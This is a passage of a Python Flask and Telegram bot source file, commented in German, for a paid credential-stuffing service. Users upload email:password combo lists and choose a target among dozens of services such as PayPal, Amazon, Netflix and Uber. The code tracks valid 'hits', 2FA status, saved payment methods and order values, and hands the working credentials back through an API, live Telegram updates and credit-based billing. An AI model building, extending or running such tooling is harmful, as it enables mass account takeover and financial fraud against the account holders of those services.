@app.route("/api/v1/keys/<int:key_id>", methods=["DELETE"])
@login_required
def api_v1_delete_key(key_id):
    u = current_user()
    ok = delete_api_key(u["id"], key_id)
    return jsonify({"ok": ok})

@app.route("/api/v1/keys/<int:key_id>/revoke", methods=["POST"])
@login_required
def api_v1_revoke_key(key_id):
    u = current_user()
    ok = revoke_api_key(u["id"], key_id)
    return jsonify({"ok": ok})

@app.route("/api/v1/me", methods=["GET"])
@api_auth_required
def api_v1_me():
    u = request._api_user
    k = request._api_key
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "user": {
        "id": u["id"], "tg_id": u["tg_id"],
        "username": u["username"], "display_name": u["display_name"],
        "balance": float(u["balance"] or 0),
        "role": u["role"],
    }, "key": {"id": k["id"], "label": k["label"], "rate_limit_per_min": k["rate_limit_per_min"]}})

@app.route("/api/v1/job", methods=["POST"])
@api_auth_required
def api_v1_start_job():
    u = request._api_user
    k = request._api_key
    # Entweder multipart Datei oder JSON mit accounts
    mode = None
    accounts = []
    if request.files.get("file"):
        mode = request.form.get("mode", "")
        try:
            raw = request.files["file"].read(MAX_FILE_SIZE_BYTES + 1)
            text = raw.decode("utf-8", errors="ignore")
            for line in text.splitlines():
                line = line.strip()
                if not line or ":" not in line:
                    continue
                e, p = line.split(":", 1)
                if e and p:
                    accounts.append((e.strip(), p.strip()))
        except Exception as ex:
            log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 400)
            return jsonify({"ok": False, "error": "file read failed: %s" % ex}), 400
    else:
        data = request.get_json(silent=True) or {}
        mode = (data.get("mode") or "").strip()
        accounts_raw = data.get("accounts") or []
        if isinstance(accounts_raw, str):
            accounts_raw = [l.strip() for l in accounts_raw.splitlines() if l.strip()]
        for item in accounts_raw:
            if ":" in item:
                e, p = item.split(":", 1)
                if e and p:
                    accounts.append((e.strip(), p.strip()))

    if mode not in ALL_MODES:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 400)
        return jsonify({"ok": False, "error": "invalid mode", "allowed_modes": list(ALL_MODES)}), 400
    if not accounts:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 400)
        return jsonify({"ok": False, "error": "no accounts"}), 400
    if len(accounts) > MAX_ACCOUNTS_PER_JOB:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 400)
        return jsonify({"ok": False, "error": "too many accounts"}), 400

    ok, res = start_job_for_user(u, mode, accounts)
    if not ok:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 400)
        return jsonify({"ok": False, "error": res}), 400
    # Markiere Job mit api_key_id
    try:
        with db() as c:
            c.execute("UPDATE jobs SET api_key_id=? WHERE id=?", (k["id"], res))
    except Exception:
        pass
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "job_id": res, "count": len(accounts), "mode": mode})

@app.route("/api/v1/job/<int:jid>", methods=["GET"])
@api_auth_required
def api_v1_job_status(jid):
    u = request._api_user
    k = request._api_key
    j = get_job(jid)
    if not j or j["user_id"] != u["id"]:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 404)
        return jsonify({"ok": False, "error": "not found"}), 404
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "job": {
        "id": j["id"], "mode": j["mode"], "status": j["status"],
        "total": j["total"], "checked": j["checked"],
        "hits": j["hits"], "bad_login": j["bad_login"],
        "no_target": j["no_target"], "connect_err": j["connect_err"],
        "money": float(j.get("money") or 0),
        "orders_total": int(j.get("orders_total") or 0),
        "with_2fa": int(j.get("with_2fa") or 0),
        "created_at": j.get("created_at"),
        "finished_at": j.get("finished_at"),
    }})

@app.route("/api/v1/job/<int:jid>/hits", methods=["GET"])
@api_auth_required
def api_v1_job_hits(jid):
    u = request._api_user
    k = request._api_key
    j = get_job(jid)
    if not j or j["user_id"] != u["id"]:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 404)
        return jsonify({"ok": False, "error": "not found"}), 404
    hits = get_job_hits(jid)
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "count": len(hits), "hits": [
        {"email": h["email"], "password": h["password"], "mode": h["mode"],
         "has_2fa": bool(h["has_2fa"]), "alive": h.get("alive", -1),
         "extra": h.get("extra") or {},
         "created_at": h["created_at"]}
        for h in hits
    ]})

@app.route("/api/v1/job/<int:jid>/stop", methods=["POST"])
@api_auth_required
def api_v1_job_stop(jid):
    u = request._api_user
    k = request._api_key
    j = get_job(jid)
    if not j or j["user_id"] != u["id"]:
        log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 404)
        return jsonify({"ok": False, "error": "not found"}), 404
    set_job_stop(jid)
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True})

@app.route("/api/v1/jobs", methods=["GET"])
@api_auth_required
def api_v1_my_jobs():
    u = request._api_user
    k = request._api_key
    jobs = get_user_jobs(u["id"], 100)
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "jobs": [
        {"id": j["id"], "mode": j["mode"], "status": j["status"],
         "total": j["total"], "checked": j["checked"], "hits": j["hits"],
         "created_at": j.get("created_at")}
        for j in jobs
    ]})

@app.route("/api/v1/hits", methods=["GET"])
@api_auth_required
def api_v1_all_hits():
    u = request._api_user
    k = request._api_key
    mode = request.args.get("mode") or None
    limit = min(5000, max(1, int(request.args.get("limit") or 1000)))
    hits = get_user_hits(u["id"], limit)
    if mode:
        hits = [h for h in hits if h["mode"] == mode]
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "count": len(hits), "hits": [
        {"email": h["email"], "password": h["password"], "mode": h["mode"],
         "has_2fa": bool(h["has_2fa"]), "alive": h.get("alive", -1),
         "extra": h.get("extra") or {},
         "created_at": h["created_at"]}
        for h in hits
    ]})

@app.route("/api/v1/stats", methods=["GET"])
@api_auth_required
def api_v1_stats():
    u = request._api_user
    k = request._api_key
    with db() as c:
        jobs_total = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=?", (u["id"],)).fetchone()["c"]
        jobs_running = c.execute("SELECT COUNT(*) c FROM jobs WHERE user_id=? AND status='running'", (u["id"],)).fetchone()["c"]
        hits_total = c.execute("SELECT COUNT(*) c FROM hits WHERE user_id=?", (u["id"],)).fetchone()["c"]
    log_api_call(k["id"], u["id"], request.path, request.method, request.remote_addr, 200)
    return jsonify({"ok": True, "stats": {
        "jobs_total": jobs_total, "jobs_running": jobs_running,
        "hits_total": hits_total,
        "balance": float(u["balance"] or 0),
    }, "modes": list(ALL_MODES)})



# ===================== LIVE UPDATES WORKER (Welle 2) =====================

_LIVE_UPDATES_ACTIVE = {}   # job_id -> {"chat_id": X, "token": Y, "last_sent": ts, "last_state": str}
_LIVE_LOCK = threading.Lock()

def start_live_updates(job_id, chat_id, token):
    with _LIVE_LOCK:
        _LIVE_UPDATES_ACTIVE[job_id] = {"chat_id": chat_id, "token": token, "last_sent": 0, "last_state": ""}
    # Sofort einen Snapshot schicken
    try:
        j = get_job(job_id)
        if j:
            text = (f"▷ <b>Job #{job_id} gestartet</b>\n\n"
                    f"Mode: <b>{j['mode']}</b>\n"
                    f"Accounts: <b>{j['total']}</b>\n"
                    f"Status: <b>{j['status']}</b>\n\n"
                    f"Updates alle 5 Sekunden...\n\n"
                    f"\ud83d\udcb3 Payment-Status kommt in Updates.")
            kb = _kb([[_btn("☰ Job-Status", f"job:view:{job_id}")],
                      [_btn("🔕 Updates aus", f"live:stop:{job_id}")]])
            tg_send_message_kb(token, chat_id, text, kb)
    except Exception as e:
        print(f"[live-updates] instant send failed: {e}")

def stop_live_updates(job_id):
    with _LIVE_LOCK:
        _LIVE_UPDATES_ACTIVE.pop(job_id, None)

def live_updates_worker():
    while True:
        try:
            now = time.time()
            with _LIVE_LOCK:
                jobs = list(_LIVE_UPDATES_ACTIVE.items())
            for job_id, info in jobs:
                try:
                    j = get_job(job_id)
                    if not j:
                        stop_live_updates(job_id)
                        continue
                    state = f"{j['status']}:{j['checked']}:{j['hits']}"
                    if now - info["last_sent"] < 5 and state == info["last_state"]:
                        continue
                    if info["last_sent"] and now - info["last_sent"] < 5:
                        continue
                    pct = (j["checked"] / j["total"] * 100) if j["total"] else 0
                    bar_len = 12
                    filled = int(bar_len * pct // 100)
                    bar = "█" * filled + "░" * (bar_len - filled)
                    try:
                        _lbl = get_order_label(j['mode'])
                    except Exception:
                        _lbl = "Orders"
                    game_info = ""
                    if j['mode'] in ('psn', 'garena', 'pubg'):
                        try:
                            _gh = get_job_hits(job_id)
                            _games = []
                            _pays = set()
                            _total = 0.0
                            for _h in _gh:
                                _ex = _h.get("extra") or {}
                                _g = _ex.get("game_product")
                                if _g and _g not in _games:
                                    _games.append(_g)
                                _p = _ex.get("payment_method")
                                if _p and _p != "keine Angabe":
                                    _pays.add(_p)
                                _pr = float(_ex.get("last_price") or 0)
                                if _pr > 0:
                                    _total += _pr
                            if _games or _pays or _total > 0:
                                game_info = "\n\n\ud83c\udfae <b>Kaeufe:</b>\n"
                                for _g in _games[:3]:
                                    game_info += "  \ud83c\udfb5 " + _g[:50] + "\n"
                                if _pays:
                                    game_info += "  \ud83d\udcb3 " + ", ".join(sorted(_pays)) + "\n"
                                if _total > 0:
                                    game_info += "  \ud83d\udcb0 " + format(_total, ".2f") + " EUR\n"
                        except Exception:
                            pass
                    pay_info = ""
                    try:
                        _hl = get_job_hits(job_id)
                        _sc = 0
                        _nsc = 0
                        for _h in _hl:
                            _ex = _h.get("extra") or {}
                            _ps = _ex.get("payment_status")
                            if _ps == "gespeichert":
                                _sc += 1
                            elif _ps == "nicht gespeichert":
                                _nsc += 1
                        if _sc > 0 or _nsc > 0:
                            pay_info = "\n\n\ud83d\udcb3 <b>Payment:</b>\n"
                            if _sc > 0:
                                pay_info += "  \u2705 " + str(_sc) + " gespeichert\n"
                            if _nsc > 0:
                                pay_info += "  \u274c " + str(_nsc) + " nicht gespeichert\n"
                    except Exception:
                        pass
                    text = (f"▷ <b>Job #{job_id} · {j['mode']}</b>\n\n"
                            f"`{bar}` {pct:.1f}%\n\n"
                            f"✅ Hits: <b>{j['hits']}</b> ({_lbl})\n"
                            f"📊 Checked: {j['checked']}/{j['total']}\n"
                            f"❌ Bad: {j['bad_login']}\n"
                            f"⚪ No Target: {j['no_target']}\n"
                            f"⚠ Errors: {j['connect_err']}\n"
                            f"Status: <b>{j['status']}</b>"
                            + pay_info + game_info)
                    kb = None
                    if j["status"] == "running":
                        kb = _kb([[_btn("⏹ Job stoppen", f"job:stop:{job_id}")],
                                  [_btn("🔕 Updates aus", f"live:stop:{job_id}")]])
                    else:
                        kb = _kb([[_btn("☰ Job Details", f"job:view:{job_id}")],
                                  [_btn("🔕 Updates aus", f"live:stop:{job_id}")]])
                    tg_send_message_kb(info["token"], info["chat_id"], text, kb)
                    with _LIVE_LOCK:
                        if job_id in _LIVE_UPDATES_ACTIVE:
                            _LIVE_UPDATES_ACTIVE[job_id]["last_sent"] = now
                            _LIVE_UPDATES_ACTIVE[job_id]["last_state"] = state
                    if j["status"] in ("done", "stopped"):
                        time.sleep(15)
                        stop_live_updates(job_id)
                except Exception as e:
                    print(f"[live-updates] job {job_id}: {e}")
        except Exception as e:
            print(f"[live-updates] loop: {e}")
        time.sleep(2)

def start_live_updates_worker():
    t = threading.Thread(target=live_updates_worker, daemon=True, name="live-updates")
    t.start()



# ===================== WELLE 2B — Bot Features =====================

# --- State für mehrstufige Aktionen (User-Datei → Mode-Auswahl) ---
_PENDING_UPLOADS = {}  # user_id -> {"accounts": [...], "filename": str, "ts": float}
_PENDING_BROADCAST = {}  # owner_id -> {"text": str, "ts": float}
_PENDING_DELETE_KEY = {}  # user_id -> {"key_id": int, "ts": float}
_PENDING_LOCK = threading.Lock()

def _cleanup_pending():
    now = time.time()
    with _PENDING_LOCK:
        for d in (_PENDING_UPLOADS, _PENDING_BROADCAST, _PENDING_DELETE_KEY):
            for k in list(d.keys()):
                if now - d[k].get("ts", 0) > 600:
                    del d[k]

def _save_upload(user_id, accounts, filename):
    with _PENDING_LOCK:
        _PENDING_UPLOADS[user_id] = {"accounts": accounts, "filename": filename, "ts": time.time()}

def _get_upload(user_id):
    _cleanup_pending()
    with _PENDING_LOCK:
        return _PENDING_UPLOADS.get(user_id)

def _clear_upload(user_id):
    with _PENDING_LOCK:
        _PENDING_UPLOADS.pop(user_id, None)

def _save_broadcast(owner_id, text):
    with _PENDING_LOCK:
        _PENDING_BROADCAST[owner_id] = {"text": text, "ts": time.time()}

def _get_broadcast(owner_id):
    _cleanup_pending()
    with _PENDING_LOCK:
        return _PENDING_BROADCAST.get(owner_id)

def _clear_broadcast(owner_id):
    with _PENDING_LOCK:
        _PENDING_BROADCAST.pop(owner_id, None)

# --- Mode-Picker Keyboard ---
def bot_mode_picker_kb():
    rows = [
        [_btn("💰 Finanzen", "up:cat:fin"),
         _btn("🛍 Shopping", "up:cat:shop")],
        [_btn("🍔 Food", "up:cat:food"),
         _btn("🎁 Bonus", "up:cat:bonus")],
        [_btn("🎬 Digital", "up:cat:digital"),
         _btn("🏨 Reisen", "up:cat:travel")],
        [_btn("🚗 Mobility", "up:cat:mob"),
         _btn("🚆 Bahn", "up:cat:train")],
        [_btn("💄 Beauty", "up:cat:beauty"),
         _btn("← Abbrechen", "up:cancel")],
    ]
    return _kb(rows)

def bot_mode_list_kb(cat):
    cats = {
        "fin": ["paypal", "check24"],
        "shop": ["amazon", "otto", "zalando", "zalando_lounge", "temu", "shein",
                 "aliexpress", "tiktok_shop", "hm", "fashionette", "lidl",
                 "thalia", "peek_cloppenburg"],
        "food": ["lieferando", "wolt", "rewe", "picnic", "flaschenpost",
                 "mcdonalds", "takeaway", "deliveroo"],
        "bonus": ["payback", "lotto24"],
        "digital": ["netflix", "psn", "snapchat", "garena", "pubg"],
        "travel": ["airbnb", "booking", "eventim"],
        "mob": ["emmy", "uber", "lime", "sixt", "miles", "freenow", "cooltra"],
        "train": ["bahnbonus"],
        "beauty": ["douglas"],
    }
    modes = cats.get(cat, [])
    rows = []
    line = []
    for m in modes:
        line.append(_btn(m, f"up:mode:{m}"))
        if len(line) >= 2:
            rows.append(line)
            line = []
    if line:
        rows.append(line)
    rows.append([_btn("← Zurück", "up:back")])
    rows.append([_btn("✕ Abbrechen", "up:cancel")])
    return _kb(rows)

# --- Bot: Text-Handler erweitern ---
_ORIGINAL_BOT_V2_HANDLER = bot_handle_command_v2

def bot_handle_command_v3(token, chat_id, user, text, msg_id=None):
    text = (text or "").strip()

    # Broadcast-Bestätigung läuft?
    if text.startswith("/broadcast") and is_owner(user):
        args = text.split(None, 1)
        if len(args) < 2 or not args[1].strip():
            return ("send", "❌ Nutzung: /broadcast &lt;nachricht&gt;", None)
        _save_broadcast(user["id"], args[1].strip())
        with db() as c:
            n = c.execute("SELECT COUNT(*) c FROM users WHERE banned=0").fetchone()["c"]
        text_confirm = (f"📢 <b>Broadcast-Vorschau</b>\n\n"
                        f"<i>{args[1].strip()[:500]}</i>\n\n"
                        f"Wird an <b>{n}</b> User gesendet. Sicher?")
        kb = _kb([
            [_btn("✅ Ja, senden", "bc:yes"), _btn("❌ Abbrechen", "bc:no")],
            [_btn("← Owner-Menü", "owner:menu")],
        ])
        return ("send", text_confirm, kb)

    if text == "/users" and is_owner(user):
        return _bot_users_page(0)

    return _ORIGINAL_BOT_V2_HANDLER(token, chat_id, user, text, msg_id)

# --- User-Liste mit Pagination ---
def _bot_users_page(page):
    per_page = 10
    with db() as c:
        total = c.execute("SELECT COUNT(*) c FROM users").fetchone()["c"]
        rows = c.execute("""SELECT id, tg_id, username, display_name, role, balance, banned
                            FROM users ORDER BY id DESC LIMIT ? OFFSET ?""",
                         (per_page, page * per_page)).fetchall()
        users = [dict(r) for r in rows]
    if not users:
        return ("send", "📭 Keine User auf dieser Seite.", _kb([[_btn("← Owner-Menü", "owner:menu")]]))
    total_pages = (total + per_page - 1) // per_page
    lines = [f"👥 <b>User-Verwaltung</b> — Seite {page+1}/{total_pages}\n"]
    btns = []
    for u in users:
        nm = u.get("display_name") or u.get("username") or f"TG {u['tg_id']}"
        flag = "🚫" if u["banned"] else "✅"
        lines.append(f"{flag} <b>{nm[:25]}</b> — {u['role']} · {int(u['balance']):,} Cr")
        btns.append([_btn(f"{flag} {nm[:20]} ({u['tg_id']})", f"owner:user:{u['tg_id']}")])
    nav = []
    if page > 0:
        nav.append(_btn("◀ Vorherige", f"users:p:{page-1}"))
    if page + 1 < total_pages:
        nav.append(_btn("Nächste ▶", f"users:p:{page+1}"))
    if nav:
        btns.append(nav)
    btns.append([_btn("← Owner-Menü", "owner:menu")])
    return ("send", "\n".join(lines), _kb(btns))

# --- Bot: Callback-Handler erweitern ---
_ORIGINAL_BOT_CALLBACK_V2 = bot_handle_callback

def bot_handle_callback_v3(token, chat_id, user, data, msg_id):
    # Broadcast-Bestätigung
    if data == "bc:yes" and is_owner(user):
        info = _get_broadcast(user["id"])
        if not info:
            return ("edit", "❌ Broadcast abgelaufen. Bitte neu senden.", _kb([[_btn("← Owner-Menü", "owner:menu")]]))
        _clear_broadcast(user["id"])
        msg = info["text"]
        with db() as c:
            recipients = [dict(r) for r in c.execute("SELECT tg_id FROM users WHERE banned=0").fetchall()]
        sent = 0
        for r in recipients:
            try:
                res = tg_send_message(token, r["tg_id"], f"📢 <b>Nachricht vom Owner:</b>\n\n{msg}")
                if res and res.get("ok"):
                    sent += 1
            except Exception:
                pass
        return ("edit", f"✅ Broadcast gesendet an <b>{sent}/{len(recipients)}</b> User.",
                _kb([[_btn("← Owner-Menü", "owner:menu")]]))

    if data == "bc:no" and is_owner(user):
        _clear_broadcast(user["id"])
        return ("edit", "❌ Broadcast abgebrochen.", _kb([[_btn("← Owner-Menü", "owner:menu")]]))

    # User-Pagination
    if data.startswith("users:p:") and is_owner(user):
        try:
            page = int(data.split(":")[-1])
        except Exception:
            page = 0
        result = _bot_users_page(page)
        return ("edit", result[1], result[2])

    # Upload-Auswahl
    if data.startswith("up:cat:") and user:
        cat = data.split(":")[-1]
        upload = _get_upload(user["id"])
        if not upload:
            return ("edit", "❌ Upload abgelaufen. Bitte Datei neu senden.", _kb([[_btn("← Hauptmenü", "menu:main")]]))
        cat_names = {"fin": "Finanzen", "shop": "Shopping", "food": "Food & Lieferung",
                     "bonus": "Bonus & Cashback", "digital": "Streaming & Digital",
                     "travel": "Reisen", "mob": "Mobility", "train": "Bahn", "beauty": "Beauty"}
        return ("edit", f"📂 <b>{cat_names.get(cat, cat)}</b>\n\nWähle den Mode:",
                bot_mode_list_kb(cat))

    if data == "up:back":
        return ("edit", "📂 <b>Kategorie wählen:</b>\n\nWelcher Bereich?",
                bot_mode_picker_kb())

    if data == "up:cancel":
        _clear_upload(user["id"])
        return ("edit", "❌ Upload abgebrochen.", _kb([[_btn("← Hauptmenü", "menu:main")]]))

    if data.startswith("up:mode:"):
        mode = data.split(":")[-1]
        upload = _get_upload(user["id"])
        if not upload:
            return ("edit", "❌ Upload abgelaufen.", _kb([[_btn("← Hauptmenü", "menu:main")]]))
        accounts = upload["accounts"]
        _clear_upload(user["id"])
        if mode not in ALL_MODES:
            return ("edit", f"❌ Mode <code>{mode}</code> unbekannt.", _kb([[_btn("← Hauptmenü", "menu:main")]]))
        ok, res = start_job_for_user(user, mode, accounts)
        if not ok:
            return ("edit", f"❌ Fehler: {res}", _kb([[_btn("← Hauptmenü", "menu:main")]]))
        job_id = res
        # Live-Updates starten
        try:
            start_live_updates(job_id, chat_id, token)
        except Exception:
            pass
        text = (f"✅ <b>Job gestartet!</b>\n\n"
                f"☰ Job #<b>{job_id}</b>\n"
                f"🎯 Mode: <b>{mode}</b>\n"
                f"📊 Accounts: <b>{len(accounts)}</b>\n\n"
                f"Live-Updates laufen alle 30 Sekunden.\n"
                f"Mit /stop {job_id} kannst du stoppen.")
        return ("edit", text, _kb([
            [_btn("☰ Job-Status", f"job:view:{job_id}")],
            [_btn("🔕 Updates aus", f"live:stop:{job_id}")],
            [_btn("← Hauptmenü", "menu:main")],
        ]))

    # Live-Updates stoppen
    if data.startswith("live:stop:"):
        try:
            jid = int(data.split(":")[-1])
        except Exception:
            return ("edit", "❌ Fehler", None)
        stop_live_updates(jid)
        return ("edit", f"🔕 Live-Updates für Job #{jid} gestoppt.",
                _kb([[_btn("← Hauptmenü", "menu:main")]]))

    # Rolle ändern (Owner only)
    if data.startswith("owner:setrole:") and is_owner(user):
        parts = data.split(":")
        # owner:setrole:<tg_id>:<role>
        try:
            tg = int(parts[2])
            role = parts[3]
        except Exception:
            return ("edit", "❌ Fehler", None)
        if role not in ("user", "admin"):
            return ("edit", "❌ Ungültige Rolle", None)
        with db() as c:
            c.execute("UPDATE users SET role=? WHERE tg_id=?", (role, tg))
        return ("edit", f"✅ Rolle von TG {tg} → <b>{role}</b>",
                _kb([[_btn("👤 User ansehen", f"owner:user:{tg}")],
                     [_btn("← Owner-Menü", "owner:menu")]]))

    # Shop-Rabatt (Owner only)
    if data.startswith("owner:discount:") and is_owner(user):
        parts = data.split(":")
        # owner:discount:<pkg_id>:<pct>
        try:
            pkg_id = parts[2]
            pct = float(parts[3])
        except Exception:
            return ("edit", "❌ Fehler", None)
        d = get_shop_discounts()
        if pct <= 0:
            d.pop(pkg_id, None)
        else:
            d[pkg_id] = pct
        set_shop_discounts(d)
        return ("edit", f"✅ Rabatt für <code>{pkg_id}</code> → <b>{pct:.0f}%</b>",
                _kb([[_btn("← Shop-Verwaltung", "owner:discounts")],
                     [_btn("← Owner-Menü", "owner:menu")]]))

    # Bestehender v2-Handler für alles andere
    return _ORIGINAL_BOT_CALLBACK_V2(token, chat_id, user, data, msg_id)

# --- Neuer Polling-Worker der v3-Handler benutzt ---
def bot_polling_worker_v3(token):
    api = tg_api_for(token)
    if not api:
        return
    print(f"[bot-poll] v3 worker startet · {token[:10]}...")
    offset = None
    conflict_count = 0
    while True:
        try:
            url = api + "/getUpdates?timeout=25"
            if offset:
                url += f"&offset={offset}"
            with urllib.request.urlopen(url, timeout=30) as r:
                data = json.loads(r.read().decode())
            if not data.get("ok"):
                time.sleep(3)
                continue
            conflict_count = 0
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1

                # Neue Datei (Document)
                doc = (upd.get("message") or {}).get("document")
                if doc:
                    msg = upd["message"]
                    chat = msg.get("chat") or {}
                    chat_id = chat.get("id")
                    file_id = doc.get("file_id")
                    fname = doc.get("file_name") or "combo.txt"
                    file_size = doc.get("file_size") or 0
                    if not chat_id or not file_id:
                        continue
                    u = get_user_by_tg(chat_id) or get_or_create_user(chat_id, chat.get("username"),
                        (chat.get("first_name") or "") + " " + (chat.get("last_name") or ""))
                    if not u:
                        continue
                    if file_size > 5 * 1024 * 1024:
                        tg_send_message_kb(token, chat_id, "❌ Datei zu groß (max 5 MB).",
                                            _kb([[_btn("← Hauptmenü", "menu:main")]]))
                        continue
                    try:
                        file_url_api = api + "/getFile?file_id=" + file_id
                        with urllib.request.urlopen(file_url_api, timeout=15) as fr:
                            finfo = json.loads(fr.read().decode())
                        if not finfo.get("ok"):
                            raise Exception("getFile failed")
                        fpath = finfo["result"]["file_path"]
                        dl_url = f"https://api.telegram.org/file/bot{token}/{fpath}"
                        with urllib.request.urlopen(dl_url, timeout=30) as dl:
                            content = dl.read().decode("utf-8", errors="ignore")
                        accounts = []
                        for line in content.splitlines():
                            line = line.strip()
                            if not line or ":" not in line:
                                continue
                            e, p = line.split(":", 1)
                            if e and p:
                                accounts.append((e.strip(), p.strip()))
                        if not accounts:
                            tg_send_message_kb(token, chat_id, "❌ Keine gültigen Accounts in Datei gefunden.",
                                                _kb([[_btn("← Hauptmenü", "menu:main")]]))
                            continue
                        if len(accounts) > MAX_ACCOUNTS_PER_JOB:
                            tg_send_message_kb(token, chat_id,
                                                f"❌ Zu viele Accounts ({len(accounts):,}).",
                                                _kb([[_btn("← Hauptmenü", "menu:main")]]))
                            continue
                        _save_upload(u["id"], accounts, fname)
                        text = (f"📂 <b>Datei empfangen</b>\n\n"
                                f"Datei: <code>{fname}</code>\n"
                                f"Accounts: <b>{len(accounts)}</b>\n"
                                f"Kosten: <b>{0 if u.get('role')=='owner' else max(1,(len(accounts)+999)//1000*1000)}</b> Credits\n\n"
                                f"Kategorie wählen:")
                        tg_send_message_kb(token, chat_id, text, bot_mode_picker_kb())
                    except Exception as ex:
                        print(f"[bot-poll v3] file download error: {ex}")
                        tg_send_message_kb(token, chat_id, f"❌ Datei-Fehler: {ex}",
                                            _kb([[_btn("← Hauptmenü", "menu:main")]]))
                    continue

                # Text-Nachricht
                msg = upd.get("message") or upd.get("edited_message")
                if msg and msg.get("text"):
                    chat = msg.get("chat") or {}
                    chat_id = chat.get("id")
                    text = msg.get("text") or ""
                    if not chat_id or not text:
                        continue
                    u = get_user_by_tg(chat_id) or get_or_create_user(chat_id, chat.get("username"),
                        (chat.get("first_name") or "") + " " + (chat.get("last_name") or ""))
                    if not u:
                        continue
                    result = bot_handle_command_v3(token, chat_id, u, text)
                    if result:
                        _, t, k = result
                        tg_send_message_kb(token, chat_id, t, k)
                    continue

                # Callback
                cb = upd.get("callback_query")
                if cb:
                    cb_id = cb.get("id")
                    cb_data = cb.get("data") or ""
                    cb_msg = cb.get("message") or {}
                    cb_chat = (cb_msg.get("chat") or {}).get("id")
                    cb_msg_id = cb_msg.get("message_id")
                    if not cb_chat:
                        continue
                    u = get_user_by_tg(cb_chat) or get_or_create_user(cb_chat)
                    if not u:
                        continue
                    result = bot_handle_callback_v3(token, cb_chat, u, cb_data, cb_msg_id)
                    if result:
                        action, t, k = result
                        if action == "edit" and cb_msg_id:
                            tg_edit_message(token, cb_chat, cb_msg_id, t, k)
                        else:
                            tg_send_message_kb(token, cb_chat, t, k)
                    tg_answer_callback(token, cb_id)
        except urllib.error.HTTPError as e:
            if e.code == 409:
                conflict_count += 1
                if conflict_count == 1 or conflict_count % 10 == 0:
                    print(f"[bot-poll v3] {token[:10]} 409 Conflict ({conflict_count}x)")
                time.sleep(15)
            else:
                time.sleep(8)
        except Exception as e:
            print(f"[bot-poll v3] {token[:10]} error: {e}")
            time.sleep(8)



# ===================== WELLE 3 — Owner-Tools + UX =====================

# --- Owner: Shop-Rabatte ---
def bot_discounts_menu():
    pkgs = [
        ("p1m", "Starter 1M"),
        ("p5m", "Basic 5M"),
        ("p10m", "Pro 10M"),
        ("p20m", "Bulk 20M"),
        ("p50m", "Mega 50M"),
    ]
    current = get_shop_discounts()
    lines = ["🛒 <b>Shop-Rabatte</b>\n"]
    for pid, label in pkgs:
        pct = current.get(pid, 0)
        lines.append(f"• <b>{label}</b> — {pct:.0f}% Rabatt")
    lines.append("\nWähle ein Paket zum Bearbeiten:")
    rows = []
    for pid, label in pkgs:
        pct = current.get(pid, 0)
        rows.append([_btn(f"{label} ({pct:.0f}%)", f"disc:edit:{pid}")])
    rows.append([_btn("← Owner-Menü", "owner:menu")])
    return ("send", "\n".join(lines), _kb(rows))

def bot_discount_edit(pid):
    current = get_shop_discounts()
    pct = current.get(pid, 0)
    labels = {"p1m": "Starter 1M", "p5m": "Basic 5M", "p10m": "Pro 10M",
              "p20m": "Bulk 20M", "p50m": "Mega 50M"}
    text = (f"🛒 <b>{labels.get(pid, pid)}</b>\n\n"
            f"Aktueller Rabatt: <b>{pct:.0f}%</b>\n\n"
            f"Wähle neuen Rabatt:")
    rows = [
        [_btn("0%", f"disc:set:{pid}:0"), _btn("5%", f"disc:set:{pid}:5")],
        [_btn("10%", f"disc:set:{pid}:10"), _btn("15%", f"disc:set:{pid}:15")],
        [_btn("20%", f"disc:set:{pid}:20"), _btn("25%", f"disc:set:{pid}:25")],
        [_btn("30%", f"disc:set:{pid}:30"), _btn("50%", f"disc:set:{pid}:50")],
        [_btn("← Zurück", "owner:discounts")],
    ]
    return ("edit", text, _kb(rows))

# --- Owner: Rolle ändern ---
def bot_role_menu(tg_id):
    u = get_user_by_tg(tg_id)
    if not u:
        return ("edit", "❌ User nicht gefunden", _kb([[_btn("← Owner-Menü", "owner:menu")]]))
    nm = u.get("display_name") or u.get("username") or f"TG {tg_id}"
    text = (f"👤 <b>Rolle ändern</b>\n\n"
            f"User: <b>{nm}</b>\n"
            f"Aktuelle Rolle: <b>{u['role']}</b>\n\n"
            f"Neue Rolle wählen:")
    rows = []
    if u["role"] != "user":
        rows.append([_btn("→ user", f"owner:setrole:{tg_id}:user")])
    if u["role"] != "admin":
        rows.append([_btn("→ admin", f"owner:setrole:{tg_id}:admin")])
    rows.append([_btn("← Zurück", f"owner:user:{tg_id}")])
    return ("edit", text, _kb(rows))

# --- Ban mit Grund ---
_PENDING_BAN = {}
_PENDING_BAN_LOCK = threading.Lock()

def _save_ban_request(owner_id, tg_id, action):
    with _PENDING_BAN_LOCK:
        _PENDING_BAN[owner_id] = {"tg_id": tg_id, "action": action, "ts": time.time()}

def _get_ban_request(owner_id):
    with _PENDING_BAN_LOCK:
        r = _PENDING_BAN.get(owner_id)
        if r and time.time() - r["ts"] < 300:
            return r
        return None

def _clear_ban_request(owner_id):
    with _PENDING_BAN_LOCK:
        _PENDING_BAN.pop(owner_id, None)

# --- Erweiterte Callback-Funktion ---
_ORIGINAL_BOT_CALLBACK_V3 = bot_handle_callback_v3

def bot_handle_callback_v4(token, chat_id, user, data, msg_id):
    # Shop-Rabatte
    if data == "owner:discounts" and is_owner(user):
        return bot_discounts_menu()

    if data.startswith("disc:edit:") and is_owner(user):
        pid = data.split(":")[-1]
        return bot_discount_edit(pid)

